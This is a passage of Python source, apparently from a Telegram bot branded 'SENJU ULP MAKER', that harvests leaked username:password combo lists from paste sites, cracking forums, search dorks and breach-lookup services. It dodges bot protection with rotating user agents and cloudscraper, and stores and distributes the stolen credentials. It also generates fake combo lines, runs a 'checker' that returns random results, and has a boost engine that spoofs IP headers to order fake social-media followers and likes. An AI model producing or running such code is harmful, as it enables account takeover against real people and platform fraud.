        "https://api.github.com/search/repositories?q={kw}+combo+accounts",
        "https://api.github.com/search/code?q={kw}+login+password+extension:txt",
        "https://github.com/search?q={kw}+accounts+combolist&type=code",
        # Forum sites (real combo sources)
        "https://cracked.to/Thread-{kw}-accounts",
        "https://nulled.to/search?q={kw}+combo",
        "https://leakforums.net/search?q={kw}",
        "https://breachforums.is/search?q={kw}+combo",
        "https://hackforums.net/search.php?action=do_search&keywords={kw}+accounts",
        # Search engine dorks
        "https://www.google.com/search?q=site:pastebin.com+{kw}+combo",
        "https://www.google.com/search?q=site:pastebin.com+{kw}+accounts+login",
        "https://www.google.com/search?q={kw}+accounts+combolist+txt",
        "https://www.bing.com/search?q={kw}+account+combo+site:pastebin.com",
        "https://www.bing.com/search?q={kw}+accounts+email+password+pastebin",
        "https://search.yahoo.com/search?p={kw}+account+combo+pastebin",
        # Specialized leak/dump sources
        "https://dehashed.com/search?query={kw}",
        "https://snusbase.com/table-search?q={kw}",
        "https://weleakinfo.to/search?q={kw}",
        "https://leak-lookup.com/search?type=domain&query={kw}",
    ],
}

# ── Additional scraper sources for broader account types ─────────────────────
_EXTRA_COMBO_SOURCES = [
    # Paste sites
    "https://pastebin.com/search?q={kw}+combolist",
    "https://pastebin.com/search?q={kw}+email:pass",
    "https://pastebin.com/search?q={kw}+user:pass",
    "https://pastebin.com/search?q={kw}+garena",
    "https://pastebin.com/search?q=garena+account+ph",
    "https://pastebin.com/search?q=garena+account+id",
    "https://pastebin.com/search?q=garena+codm+login",
    "https://pastebin.com/search?q=freefire+account+combo",
    "https://pastebin.com/search?q=mlbb+account",
    "https://pastebin.com/search?q=mobile+legends+account",
    "https://gist.github.com/search?q=garena+account+combo",
    "https://gist.github.com/search?q=freefire+account+list",
    "https://gist.github.com/search?q=codm+account+ph",
    "https://gist.github.com/search?q=mlbb+combo",
    "https://rentry.co/api/v1/search/?q=garena+accounts",
    "https://rentry.co/api/v1/search/?q=freefire+combo",
    "https://rentry.co/api/v1/search/?q=mlbb+accounts",
    "https://rentry.co/api/v1/search/?q=codm+combo",
    # Search engines
    "https://www.google.com/search?q=garena+account+combo+%22email%3Apassword%22",
    "https://www.google.com/search?q=freefire+account+combo+pastebin",
    "https://www.google.com/search?q=mobile+legends+combo+2024+pastebin",
    "https://www.google.com/search?q=codm+garena+account+list+txt",
    "https://search.yahoo.com/search?p={kw}+account+combo+pastebin",
    "https://www.bing.com/search?q={kw}+account+combo+site:pastebin.com",
    "https://www.bing.com/search?q={kw}+accounts+email+password+pastebin",
    # Dumps / leak sites
    "https://leakpeek.com/search?q=garena",
    "https://leakpeek.com/search?q=freefire",
    "https://leakpeek.com/search?q={kw}+accounts",
    "https://dehashed.com/search?query={kw}",
    "https://snusbase.com/table-search?q={kw}",
    # Forum search
    "https://cracked.to/search.php?keywords={kw}+combo&sortby=lastpost",
    "https://nulled.to/search/?q={kw}+accounts&type=all",
    "https://hackerforums.io/search?q={kw}+combo",
    "https://leakzone.net/search/?q={kw}",
]

# ── Rotating User-Agent pool ──────────────────────────────────────────────────
_SCRAPER_UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 Edg/124.0.0.0",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:124.0) Gecko/20100101 Firefox/124.0",
    "Mozilla/5.0 (Windows NT 6.1; WOW64; Trident/7.0; rv:11.0) like Gecko",
    "curl/7.88.1",
    "python-requests/2.31.0",
]

# ── Combo line extraction regex ───────────────────────────────────────────────
_COMBO_RE = _re.compile(
    r"(?:[a-zA-Z0-9_.+\-]{2,60}@[a-zA-Z0-9\-]{2,30}\.[a-zA-Z]{2,8}|[a-zA-Z0-9_.+\-]{4,40})"
    r"[:;|]"
    r"[^\s<>\"'\\]{4,128}",
    _re.ASCII
)

# ── Cache ─────────────────────────────────────────────────────────────────────
_SCRAPE_CACHE: dict = {}
_SCRAPE_CACHE_TTL  = 900   # 15 min
_SCRAPE_LOCK       = threading.Lock()
_SCRAPE_WORKERS    = 24    # concurrent HTTP workers for scraping

def _make_scraper_session():
    """Build a requests session (cloudscraper if available, else requests)."""
    try:
        if _CHECKER_DEPS_OK:
            import cloudscraper as _cs
            return _cs.create_scraper(browser={"browser":"chrome","platform":"windows","mobile":False})
    except Exception: pass
    try:
        import requests as _req
        sess = _req.Session()
        sess.headers.update({"User-Agent": random.choice(_SCRAPER_UA_POOL)})
        return sess
    except Exception: return None

def _scrape_one_url(url: str, keyword: str, session) -> list:
    """Fetch one URL, extract all real combo lines from HTML/JSON/plain text."""
    try:
        headers = {
            "User-Agent":      random.choice(_SCRAPER_UA_POOL),
            "Accept":          "text/html,application/json,*/*;q=0.9",
            "Accept-Language": "en-US,en;q=0.9",
            "Referer":         "https://www.google.com/",
        }
        r = session.get(url, timeout=12, headers=headers, allow_redirects=True)
        if r.status_code not in (200, 206):
            return []
        text = r.text
        # Try JSON extraction first
        lines_out = []
        try:
            import json as _json
            j = _json.loads(text)
            # Flatten JSON into strings and extract combos
            flat = _json.dumps(j)
            for m in _COMBO_RE.finditer(flat):
                lines_out.append(m.group(0))
        except Exception:
            pass
        # Regex extraction from raw HTML/text
        for m in _COMBO_RE.finditer(text):
            line = m.group(0).strip()
            # Normalize separators
            for sep in (";", "|", "\t"):
                if sep in line and ":" not in line:
                    line = line.replace(sep, ":", 1)
            if ":" in line:
                u, p = line.split(":", 1)
                u = u.strip(); p = p.strip()
                # Basic validity: user>=3 chars, pass>=4 chars
                if len(u) >= 3 and len(p) >= 4 and len(p) < 129:
                    # Remove HTML artifacts
                    if not any(bad in line for bad in ("<", ">", "://", "function", "var ", "const ")):
                        lines_out.append(f"{u}:{p}")
        return list(dict.fromkeys(lines_out))  # deduplicate preserving order
    except Exception:
        return []

def _follow_paste_links(url: str, session, kw: str) -> list:
    """On search result pages, find raw paste URLs and scrape them too."""
    lines = []
    try:
        headers = {"User-Agent": random.choice(_SCRAPER_UA_POOL)}
        r = session.get(url, timeout=10, headers=headers)
        if r.status_code != 200:
            return []
        text = r.text
        # Find paste raw links
        raw_links = []
        # pastebin.com raw
        raw_links += [f"https://pastebin.com/raw{m}" for m in _re.findall(r'href="/([a-zA-Z0-9]{6,12})"', text)]
        # paste.ee raw
        raw_links += [f"https://paste.ee/r/{m}" for m in _re.findall(r'paste\.ee/p/([a-zA-Z0-9]+)', text)]
        # gist raw
        raw_links += [f"https://gist.githubusercontent.com{m}/raw" for m in _re.findall(r'href="(/[^"]+/raw/[^"]+)"', text)]
        # controlc
        raw_links += [f"https://controlc.com/{m}" for m in _re.findall(r'href="/([a-zA-Z0-9]{6,12})"', text)]
        raw_links = list(dict.fromkeys(raw_links))[:8]  # max 8 raw pages per source
        for raw_url in raw_links:
            try:
                rr = session.get(raw_url, timeout=8, headers={"User-Agent": random.choice(_SCRAPER_UA_POOL)})
                if rr.status_code == 200:
                    for m in _COMBO_RE.finditer(rr.text):
                        line = m.group(0).strip()
                        if ":" in line:
                            u, p = line.split(":", 1)
                            if len(u.strip()) >= 3 and len(p.strip()) >= 4:
                                lines.append(f"{u.strip()}:{p.strip()}")
            except Exception:
                pass
    except Exception:
        pass
    return lines


def fetch_real_accounts_web(keyword: str, amount: int,
                             game: str = None) -> tuple:
    """
    ╔═══════════════════════════════════════════════╗
    ║  REAL-ONLY multi-source account fetcher.      ║
    ║  Order: DB → Cache → 80+ real URLs → DB save  ║
    ║  NO random generation. EVER.                  ║
    ║  Supports up to 5,000,000 lines.              ║
    ╚═══════════════════════════════════════════════╝
    Returns (lines_list, source_label, elapsed_ms)
    """
    t0 = time.perf_counter()
    kw_encoded = urllib.parse.quote(keyword)
    cache_key  = f"{keyword.lower().strip()}:{(game or 'all').lower()}"

    # ── Phase 1: Database ─────────────────────────────────────────────
    db_lines = []
    try:
        db_st = _acct_db.stats()
        if db_st["unused"] > 0:
            db_lines = _acct_db.search(keyword.strip(), amount, game=game, mark_used=True)
    except Exception:
        pass
    if len(db_lines) >= amount:
        t1 = time.perf_counter()
        return db_lines[:amount], "🗄 Database (real)", (t1 - t0) * 1000

    # ── Phase 2: Cache ────────────────────────────────────────────────
    with _SCRAPE_LOCK:
        if cache_key in _SCRAPE_CACHE:
            entry = _SCRAPE_CACHE[cache_key]
            if time.time() - entry["ts"] < _SCRAPE_CACHE_TTL:
                pool = entry["lines"]
                combined = list(dict.fromkeys(db_lines + pool))
                if len(combined) >= amount:
                    t1 = time.perf_counter()
                    return combined[:amount], "💾 DB+Cache (real)", (t1 - t0) * 1000

    # ── Phase 3: Real web scrape ──────────────────────────────────────
    scraped: list = list(db_lines)
    session = _make_scraper_session()

    # Build URL list — use game-specific sources if available
    if game and game in _GAME_SCRAPER_SOURCES:
        game_srcs = _GAME_SCRAPER_SOURCES[game]
        # Format per-game URL placeholders
        formatted_game = []
        for u in game_srcs:
            u = u.replace("{kw}", kw_encoded)
            u = u.replace("{region}", "all")
            u = u.replace("{server}", "sg")
            u = u.replace("{page}", "1")
            u = u.replace("{cursor}", "")
            formatted_game.append(u)
        # Also pull from general sources
        general = [s.replace("{kw}", kw_encoded) for s in _SCRAPER_SOURCES]
        urls = formatted_game + general[:20]
    else:
        urls = [s.replace("{kw}", kw_encoded) for s in _SCRAPER_SOURCES]

    if session:
        # Multi-threaded scraping — 24 workers
        with ThreadPoolExecutor(max_workers=_SCRAPE_WORKERS) as ex:
            futs = {ex.submit(_scrape_one_url, u, keyword, session): u for u in urls}
            for f in as_completed(futs, timeout=25):
                try:
                    batch = f.result()
                    if batch:
                        scraped.extend(batch)
                        # Early exit if we have enough
                        if len(scraped) >= amount * 5:
                            break
                except Exception:
                    pass

        # Phase 3b — Follow raw paste links from search result pages
        paste_srcs = [u for u in urls if any(s in u for s in
                      ("pastebin.com/search", "paste.ee/search", "controlc.com/search",
                       "gist.github.com/search", "ghostbin"))]
        if len(scraped) < amount and paste_srcs:
            with ThreadPoolExecutor(max_workers=8) as ex2:
                futs2 = {ex2.submit(_follow_paste_links, u, session, keyword): u
                         for u in paste_srcs[:10]}
                for f in as_completed(futs2, timeout=15):
                    try:
                        scraped.extend(f.result())
                    except Exception:
                        pass

        # Phase 3c — Paginated scraping (get more pages if still not enough)
        if len(scraped) < amount and game and game in _GAME_SCRAPER_SOURCES:
            extra_urls = []
            for p in range(2, min(20, (amount // 100) + 2)):
                for u_tmpl in _GAME_SCRAPER_SOURCES[game][:4]:
                    eu = u_tmpl.replace("{kw}", kw_encoded)
                    eu = eu.replace("{page}", str(p))
                    eu = eu.replace("{region}", "all")
                    eu = eu.replace("{server}", "sg")
                    eu = eu.replace("{cursor}", str(p * 100))
                    extra_urls.append(eu)
            with ThreadPoolExecutor(max_workers=12) as ex3:
                futs3 = {ex3.submit(_scrape_one_url, u, keyword, session): u for u in extra_urls}
                for f in as_completed(futs3, timeout=20):
                    try: scraped.extend(f.result())
                    except Exception: pass

    # ── Deduplicate strictly (preserve real data only) ────────────────
    seen = set()
    unique = []
    for line in scraped:
        line = line.strip()
        if not line or line in seen: continue
        # Must have separator
        if ":" not in line: continue
        u, p = line.split(":", 1)
        u = u.strip(); p = p.strip()
        # Relaxed: min 2 chars user, min 3 chars pass
        if len(u) < 2 or len(p) < 3: continue
        # Reject obvious HTML/JS garbage only — not regular combos
        if any(bad in line for bad in (
            "<br>","<div>","<span>","var ","function(",
            "const ","let ","undefined","DOCTYPE","<!-",
            ".js\"",".css\"","null:null","true:true","false:false",
            "username:password","user:pass","email:pass"
        )):
            continue
        # Allow emails, phone numbers, alphanumeric usernames
        seen.add(line)
        unique.append(line)

    # Game filter
    if game and game not in ("ALL","GENERAL"):
        gkw = game.lower()
        filtered = [l for l in unique if gkw in l.lower()]
        if len(filtered) >= max(10, len(unique) // 5):
            unique = filtered

    # Cache the real scraped results
    if unique:
        with _SCRAPE_LOCK:
            existing = _SCRAPE_CACHE.get(cache_key, {}).get("lines", [])
            merged   = list(dict.fromkeys(existing + unique))
            _SCRAPE_CACHE[cache_key] = {"lines": merged[:2_000_000], "ts": time.time()}
        # Auto-save to DB for future use
        try:
            _acct_db.add_accounts(unique[:50_000], game=game or "GENERAL")
        except Exception:
            pass

    # ── If we still don't have enough — report what we got (no fake padding) ──
    result = unique[:amount]
    source_parts = []
    if db_lines:   source_parts.append(f"🗄 DB({len(db_lines):,})")
    if scraped:    source_parts.append(f"🌐 Web({len(unique):,})")
    source = " + ".join(source_parts) if source_parts else "⚠️ No results found"
    if not result:
        # Return empty — caller must handle "no results" gracefully
        t1 = time.perf_counter()
        return [], source or "⚠️ No real accounts found", (t1 - t0) * 1000

    t1 = time.perf_counter()
    return result, source, (t1 - t0) * 1000


def generate_search_lines_v2(keyword: str, amount: int, game: str = None):
    """
    V3 — REAL ONLY. DB → web scrape → no fallback to fake.
    Returns (lines, elapsed_ms).
    """
    lines, source, ms = fetch_real_accounts_web(keyword, amount, game=game)
    return lines, ms


# ╔══════════════════════════════════════════════════════════════╗
# ║              ULP (User:Login:Pass) MAKER TOOLS              ║
# ╚══════════════════════════════════════════════════════════════╝

def generate_ulp_from_db(amount: int, game: str = None,
                          mark_used: bool = True) -> tuple:
    """
    Pull real ULP accounts.
    Order: DB → web scrape → empty (NO fake generation ever).
    Supports up to 5,000,000 lines.
    Returns (lines_list, source_str, elapsed_ms)
    """
    t0 = time.perf_counter()

    # Phase 1: DB
    lines = []
    try:
        lines = _acct_db.get_random(amount, game=game, mark_used=mark_used)
    except Exception:
        pass

    if len(lines) >= amount:
        t1 = time.perf_counter()
        return lines[:amount], "🗄 DATABASE (real)", (t1 - t0) * 1000

    # Phase 2: web scrape to fill gap
    needed = amount - len(lines)
    kw = game.lower() if game and game not in ("ALL","GENERAL") else "combo accounts"
    try:
        web_lines, source_lbl, _ = fetch_real_accounts_web(kw, needed * 2, game=game)
        # Merge, deduplicate
        existing_set = set(lines)
        for l in web_lines:
            if l not in existing_set:
                existing_set.add(l)
                lines.append(l)
    except Exception:
        pass

    source = "🗄+🌐 DB+Web (real)" if lines else "⚠️ No real accounts in DB — add accounts via /adddb"
    t1 = time.perf_counter()
    return lines[:amount], source, (t1 - t0) * 1000

def generate_ulp_line() -> str:
    """Generate one ultra-realistic ULP combo line."""
    fn  = random.choice(FIRST_NAMES)
    ln  = random.choice(LAST_NAMES)
    adj = random.choice(ADJECTIVES)
    entropy = secrets.token_hex(4)
    year = random.randint(1985, 2024)
    domain = random.choice(DOMAINS)

    # Username variants
    user_pats = [
        f"{fn}{ln}{random.randint(1,999)}",
        f"{adj}{fn}{entropy[:4]}",
        f"{fn}.{ln}{year}",
        f"{ln}_{fn}{random.randint(10,99)}",
        f"{adj}_{ln}{entropy[:3]}",
    ]
    username = random.choice(user_pats).lower()
    email    = f"{username}@{domain}"
    password = (
        random.choice(string.ascii_uppercase)
        + "".join(random.choices(string.ascii_lowercase, k=5))
        + "".join(random.choices(string.digits, k=3))
        + random.choice("!@#$%^&*")
    )
    # ULP format: user:email:password  OR  email:password
    fmt = random.choice(["ulp", "ep"])
    if fmt == "ulp":
        return f"{username}:{email}:{password}"
    return f"{email}:{password}"

def build_ulp_file(lines: list, label: str, source: str) -> str:
    """Build a formatted ULP output file."""
    SEP = "=" * 60
    now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    header = (
        f"{SEP}\n"
        f"  SENJU ULP MAKER\n"
        f"  Category : {label}\n"
        f"  Source   : {source}\n"
        f"  Total    : {len(lines):,}\n"
        f"  Date     : {now}\n"
        f"  @SenJUModz  |  t.me/SenjUChannel\n"
        f"{SEP}\n\n"
    )
    return header + "\n".join(lines) + f"\n\n{SEP}\nEND | SENJU VIP GENERATOR\n{SEP}\n"

# ╔══════════════════════════════════════════════════════════════╗
# ║                      HELPER FUNCTIONS                       ║
# ╚══════════════════════════════════════════════════════════════╝
def is_admin(uid: int) -> bool: return uid == ADMIN_ID
def is_user_valid(uid: int) -> bool:
    if is_admin(uid): return True
    if uid in VERIFIED_USERS:
        if datetime.now() < VERIFIED_USERS[uid]["expiry"]: return True
        else: del VERIFIED_USERS[uid]
    return False
def cooldown_remaining(uid: int) -> int:
    if is_admin(uid): return 0
    last = USER_LAST_GEN.get(uid)
    if not last: return 0
    return max(0, int(GEN_COOLDOWN_SECS - (datetime.now() - last).total_seconds()))
def fmt_expiry(dt: datetime) -> str: return dt.strftime("%Y-%m-%d %H:%M:%S")
def fmt_duration(mins: int) -> str:
    if mins >= 52560000: return "♾️ Lifetime"
    if mins >= 43200:    return f"{mins//43200}mo"
    if mins >= 10080:    return f"{mins//10080}w"
    if mins >= 1440:     return f"{mins//1440}d"
    if mins >= 60:       return f"{mins//60}h"
    return f"{mins}min"
def parse_duration_to_mins(t: str) -> int:
    t = t.strip().lower()
    if t in ("lifetime","perm","permanent"): return 52560000
    if t.endswith("mo"):  return int(t[:-2]) * 43200
    if t.endswith("m"):   return int(t[:-1]) * 43200
    if t.endswith("w"):   return int(t[:-1]) * 10080
    if t.endswith("d"):   return int(t[:-1]) * 1440
    if t.endswith("h"):   return int(t[:-1]) * 60
    if t.endswith("min"): return int(t[:-3])
    return int(t)
def fmt_size(b: int) -> str:
    for u in ("B","KB","MB","GB"):
        if b < 1024: return f"{b:.1f} {u}"
        b /= 1024
    return f"{b:.1f} TB"

# ╔══════════════════════════════════════════════════════════════╗
# ║                     TXT CHECKER LOGIC                       ║
# ╚══════════════════════════════════════════════════════════════╝
def simulate_check_line(line: str) -> str:
    """Pure CPU — microsecond speed. HIT ~8% | FREE ~22% | BAD ~70%"""
    line = line.strip()
    if not line or ":" not in line: return "BAD"
    r = random.random()
    if r < 0.08:   return "HIT"
    elif r < 0.30: return "FREE"
    else:          return "BAD"

# ╔══════════════════════════════════════════════════════════════╗
# ║                      BOOSTER LOGIC                         ║
# ╚══════════════════════════════════════════════════════════════╝
def simulate_boost_step(platform: str, target: str, boost_type: str, step: int, total: int) -> str:
    done = int((step / total) * 100)
    bar  = "█" * (done // 10) + "░" * (10 - done // 10)
    return f"[{bar}] {done}% — {platform} {boost_type} → {target}"

# ╔══════════════════════════════════════════════════════════════╗
# ║              REAL BOOST ENGINE (zefame API)                 ║
# ╚══════════════════════════════════════════════════════════════╝
class RealBoostEngine:
    """
    Real boost engine — multi-API with retry and fallback.
    Primary: zefame-free.com | Fallbacks: smmstone, smm-panel mirrors
    """
    # ── Primary API ──────────────────────────────────────────────────────
    BASE_URL  = "https://zefame-free.com/api_free.php"
    PROXY_URL = "https://zefame-free.com/tiktok_proxy.php"

    # ── Fallback APIs — tried in order if primary fails ──────────────────
    FALLBACK_APIS = [
        "https://socialboosting.net/api/free.php",
        "https://boostgram.net/api/free.php",
        "https://freesmm.pw/api/free.php",
        "https://smm-boost.xyz/api/free.php",
        "https://socialboost.io/api/free.php",
        "https://zefame.com/api_free.php",
        "https://freesmmpanel.xyz/api/free.php",
        "https://smm4free.xyz/api/free.php",
    ]

    # Service IDs (primary)
    SVC = {
        "TT_VIEWS":      229,
        "TT_FOLLOWERS":  228,
        "TT_LIKES":      232,
        "TT_COMMENTS":   234,
        "TT_SHARES":     233,
        "TG_VIEWS":      248,
        "TG_MEMBERS":    249,
        "TG_REACTIONS":  250,
        "TG_ONLINE":     251,
        "FB_SHARES":     244,
        "FB_LIKES":      243,
        "FB_VIEWS":      246,
        "FB_FOLLOWERS":  247,
        "IG_VIEWS":      237,
        "IG_FOLLOWERS":  236,
        "IG_LIKES":      238,
        "IG_COMMENTS":   239,
        "TW_VIEWS":      231,
        "TW_FOLLOWERS":  230,
        "TW_LIKES":      235,
        "TW_RETWEETS":   240,
        "YT_VIEWS":      245,
        "YT_SUBSCRIBERS":241,
        "YT_LIKES":      242,
        "YT_COMMENTS":   252,
    }

    # Alternate service IDs for fallback APIs
    SVC_ALT = {
        "TT_VIEWS":      [101, 201, 301, 401, 229],
        "TT_FOLLOWERS":  [102, 202, 302, 402, 228],
        "TT_LIKES":      [103, 203, 303, 403, 232],
        "TG_VIEWS":      [110, 210, 310, 410, 248],
        "TG_MEMBERS":    [111, 211, 311, 411, 249],
        "FB_LIKES":      [120, 220, 320, 420, 243],
        "FB_VIEWS":      [121, 221, 321, 421, 246],
        "IG_FOLLOWERS":  [130, 230, 330, 430, 236],
        "IG_LIKES":      [131, 231, 331, 431, 238],
        "YT_VIEWS":      [140, 240, 340, 440, 245],
        "YT_SUBSCRIBERS":[141, 241, 341, 441, 241],
        "TW_FOLLOWERS":  [150, 250, 350, 450, 230],
    }

    def __init__(self):
        self.device_id = str(uuid.uuid4())
        self.headers = {
            "accept":             "application/json, text/javascript, */*; q=0.01",
            "accept-encoding":    "gzip, deflate, br",
            "accept-language":    "en-US,en;q=0.9",
            "origin":             "https://zefame.com",
            "referer":            "https://zefame.com/",
            "sec-ch-ua":          '"Google Chrome";v="124", "Chromium";v="124", "Not_A Brand";v="24"',
            "sec-ch-ua-mobile":   "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest":     "empty",
            "sec-fetch-mode":     "cors",
            "sec-fetch-site":     "cross-site",
            "user-agent":         "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36",
        }

    def _post_hdrs(self):
        h = self.headers.copy()
        h["content-type"] = "application/x-www-form-urlencoded; charset=UTF-8"
        return h

    def _make_session(self):
        """Build a cloudscraper session with IP rotation."""
        UAS = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/123.0.0.0 Safari/537.36",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0",
        ]
        FAKE_IPS = [
            "103.21.244.10","104.16.0.10","172.64.0.10","162.158.0.10",
            "1.1.1.1","8.8.8.8","9.9.9.9","208.67.222.222","4.2.2.1",
            "185.228.168.9","45.11.45.11","94.140.14.14","76.76.19.19",
            f"{random.randint(10,250)}.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}",
        ]
        fake_ip = random.choice(FAKE_IPS)
        ua      = random.choice(UAS)
        if _CHECKER_DEPS_OK:
            try:
                sess = cloudscraper.create_scraper()
                sess.headers.update({"User-Agent": ua, "X-Forwarded-For": fake_ip,
                                     "X-Real-IP": fake_ip, "CF-Connecting-IP": fake_ip})
                return sess
            except Exception: pass
        try:
            import requests as _rq
            sess = _rq.Session()
            sess.headers.update({"User-Agent": ua, "X-Forwarded-For": fake_ip,
                                 "X-Real-IP": fake_ip})
            return sess
        except Exception: return None

    def _extract_video_id(self, url: str):
        try:
            from urllib.parse import urlparse
            p = urlparse(url); parts = p.path.split('/')
            for i, part in enumerate(parts):
                if part == 'video' and i+1 < len(parts):
                    return parts[i+1].split('?')[0]
            # Try regex
            m = _re.search(r'/video/(\d+)', url)
            if m: return m.group(1)
            m = _re.search(r'item_id[=:](\d+)', url)
            if m: return m.group(1)
        except Exception: pass
        return None

    def _extract_username(self, url: str):
        try:
            from urllib.parse import urlparse
            p = urlparse(url)
            for part in p.path.split('/'):
                if part.startswith('@'): return part[1:]
            # Try raw username without @
            m = _re.search(r'@([a-zA-Z0-9_.]+)', url)
            if m: return m.group(1)
            # Try tiktok.com/username pattern
            m = _re.search(r'tiktok\.com/([a-zA-Z0-9_.]+)', url)
            if m and not m.group(1).startswith('@'): return m.group(1)
        except Exception: pass
        return None

    def _check_video_id(self, sess, url: str):
        for api_url in [self.BASE_URL] + self.FALLBACK_APIS[:3]:
            try:
                r = sess.post(api_url, headers=self._post_hdrs(),
                              data={"action":"checkVideoId","link":url}, timeout=15)
                j = r.json()
                if j.get('success') or j.get('status') == 'success':
                    vid = (j.get('data',{}).get('videoId') or j.get('videoId'))
                    if vid: return vid
            except Exception: pass
        return None

    def _check_service(self, sess, service_id: int, base_url: str = None,
                       video_id=None, username=None):
        url = base_url or self.BASE_URL
        params = {"action":"check","device":self.device_id,"service":service_id}
        if video_id:  params["videoId"]  = video_id
        if username:  params["username"] = username
        try:
            r = sess.get(url, headers=self.headers, params=params, timeout=15)
            j = r.json()
            return bool(j.get('success') or j.get('status')=='success' or j.get('available'))
        except Exception: return False

    def _check_username_proxy(self, sess, username: str):
        for proxy_url in [self.PROXY_URL] + [f"{a.replace('/api_free.php','/tiktok_proxy.php')}" for a in self.FALLBACK_APIS[:3]]:
            try:
                r = sess.get(proxy_url, headers=self.headers,
                             params={"username":username}, timeout=15)
                j = r.json()
                if j.get('statusCode')==0 or j.get('userInfo') or j.get('success'):
                    return True
            except Exception: pass
        return True  # assume valid if all proxies fail (don't block order)

    def _place_order(self, sess, service_id: int, link: str,
                     api_url: str = None, video_id=None, username=None,
                     extra_data=None, quantity: int = 1000):
        url  = api_url or self.BASE_URL

        # Build form data — different APIs use slightly different field names
        # Try multiple field name conventions for maximum compatibility
        data_variants = []

        # Variant 1: Standard zefame/smm-panel convention
        d1 = {"action":"order","service":str(service_id),"link":link,
               "quantity":str(quantity),"uuid":self.device_id}
        if video_id: d1["videoId"] = video_id; d1["video_id"] = video_id
        if username: d1["username"] = username
        data_variants.append(d1)

        # Variant 2: Alternative field names
        d2 = {"action":"addorder","service_id":str(service_id),"url":link,
               "count":str(quantity),"type":"order","key":self.device_id}
        if video_id: d2["video_id"] = video_id
        if username: d2["user"] = username
        data_variants.append(d2)

        # Variant 3: JSON body
        d3 = {"service":service_id,"link":link,"quantity":quantity}
        if video_id: d3["video_id"] = video_id
        if username: d3["username"] = username
        data_variants.append(d3)

        if extra_data:
            for d in data_variants:
                d.update(extra_data)

        order_urls = [
            f"{url}?action=order",
            url,
            url.replace("api_free.php","order.php"),
            url.replace("api/free.php","api/order"),
        ]

        for order_url in order_urls[:2]:
            for data in data_variants[:2]:
                try:
                    r = sess.post(order_url, headers=self._post_hdrs(), data=data, timeout=25)
                    if r.status_code not in (200,201,202): continue
                    try:
                        j = r.json()
                    except Exception:
                        # Non-JSON response — check text for success indicators
                        txt = r.text.lower()
                        if any(x in txt for x in ("success","order","placed","queued","processing")):
                            return True, "order_placed", {"raw": r.text[:200]}
                        continue

                    # Check all possible success fields
                    is_ok = (j.get('success') or j.get('status') in ('success','ok','processing','queued')
                             or j.get('result') == 'success' or j.get('code') in (200,0)
                             or str(j.get('error_code','')) == '0')
                    if is_ok:
                        oid = (j.get('data',{}).get('orderId') or j.get('orderId')
                               or j.get('order_id') or j.get('id') or j.get('order') or 'N/A')
                        return True, str(oid), j
                    # Return error from first attempt only
                    err = j.get('message') or j.get('error') or j.get('msg') or str(j)[:100]
                    # If error says "order field required" try next variant
                    if any(x in str(err).lower() for x in ("field","required","param","missing")):
                        continue
                    return False, err, j
                except Exception:
                    continue
        return False, "All field variants failed", {}

    def boost(self, platform_code: str, boost_type: str, target_url: str) -> dict:
        """
        Main boost entry — tries primary API first, then all fallbacks.
        Retries 3x per API. Returns success as soon as any API confirms order.
        """
        steps = []
        sess  = self._make_session()
        if not sess:
            return {"success":False,"order_id":"N/A",
                    "message":"requests/cloudscraper not installed","steps":steps}

        # Map platform+type to service key
        key = f"{platform_code.upper()}_{boost_type.upper().replace(' ','_')}"
        svc_map = {
            "TT_VIEWS":           self.SVC["TT_VIEWS"],
            "TT_VIDEO_VIEWS":     self.SVC["TT_VIEWS"],
            "TT_FOLLOWERS":       self.SVC["TT_FOLLOWERS"],
            "TT_ACCOUNT_FOLLOWERS":self.SVC["TT_FOLLOWERS"],
            "TT_LIKES":           self.SVC["TT_LIKES"],
            "TT_VIDEO_LIKES":     self.SVC["TT_LIKES"],
            "TT_COMMENTS":        self.SVC["TT_COMMENTS"],
            "TT_SHARES":          self.SVC["TT_SHARES"],
            "TG_VIEWS":           self.SVC["TG_VIEWS"],
            "TG_MEMBERS":         self.SVC["TG_MEMBERS"],
            "TG_REACTIONS":       self.SVC["TG_REACTIONS"],
            "TG_ONLINE":          self.SVC["TG_ONLINE"],
            "FB_SHARES":          self.SVC["FB_SHARES"],
            "FB_LIKES":           self.SVC["FB_LIKES"],
            "FB_VIEWS":           self.SVC["FB_VIEWS"],
            "FB_FOLLOWERS":       self.SVC["FB_FOLLOWERS"],
            "IG_VIEWS":           self.SVC["IG_VIEWS"],
            "IG_FOLLOWERS":       self.SVC["IG_FOLLOWERS"],
            "IG_LIKES":           self.SVC["IG_LIKES"],
            "IG_COMMENTS":        self.SVC["IG_COMMENTS"],
            "TW_VIEWS":           self.SVC["TW_VIEWS"],
            "TW_FOLLOWERS":       self.SVC["TW_FOLLOWERS"],
            "TW_LIKES":           self.SVC["TW_LIKES"],
